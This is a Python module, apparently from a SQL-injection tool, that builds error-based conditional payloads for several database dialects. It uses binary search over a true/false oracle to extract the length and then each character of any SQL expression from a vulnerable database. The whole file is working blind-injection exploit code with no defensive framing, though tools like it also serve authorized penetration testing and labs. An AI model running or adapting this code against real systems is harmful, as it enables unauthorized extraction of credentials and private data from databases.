from __future__ import annotations

from typing import Callable

from .dialects import Dialect

Ask = Callable[[str], bool]


def conditional_error_payload(condition: str, d: Dialect, prefix: str = "xyz") -> str:
    if not d.error_expr:
        raise NotImplementedError(f"error_expr not defined for dialect {d.name!r}")
    subquery = f"(SELECT CASE WHEN ({condition}) THEN {d.error_expr} ELSE '' END{d.from_dual})"
    return d.concat(f"{prefix}'", subquery, "'")


def extract_length(ask: Ask, expr: str, d: Dialect, max_len: int = 40) -> int:
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if ask(f"{d.length}(({expr}))>={mid}"):
            lo = mid
        else:
            hi = mid - 1
    return lo


def extract_char(ask: Ask, expr: str, pos: int, d: Dialect, lo: int = 32, hi: int = 126) -> str:
    while lo < hi:
        mid = (lo + hi) // 2
        if ask(f"{d.ascii}({d.substr}(({expr}),{pos},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def extract_string(
    ask: Ask,
    expr: str,
    d: Dialect,
    max_len: int = 40,
    on_char: Callable[[int, str], None] | None = None,
) -> str:
    n = extract_length(ask, expr, d, max_len)
    chars: list[str] = []
    for pos in range(1, n + 1):
        ch = extract_char(ask, expr, pos, d)
        chars.append(ch)
        if on_char:
            on_char(pos, ch)
    return "".join(chars)
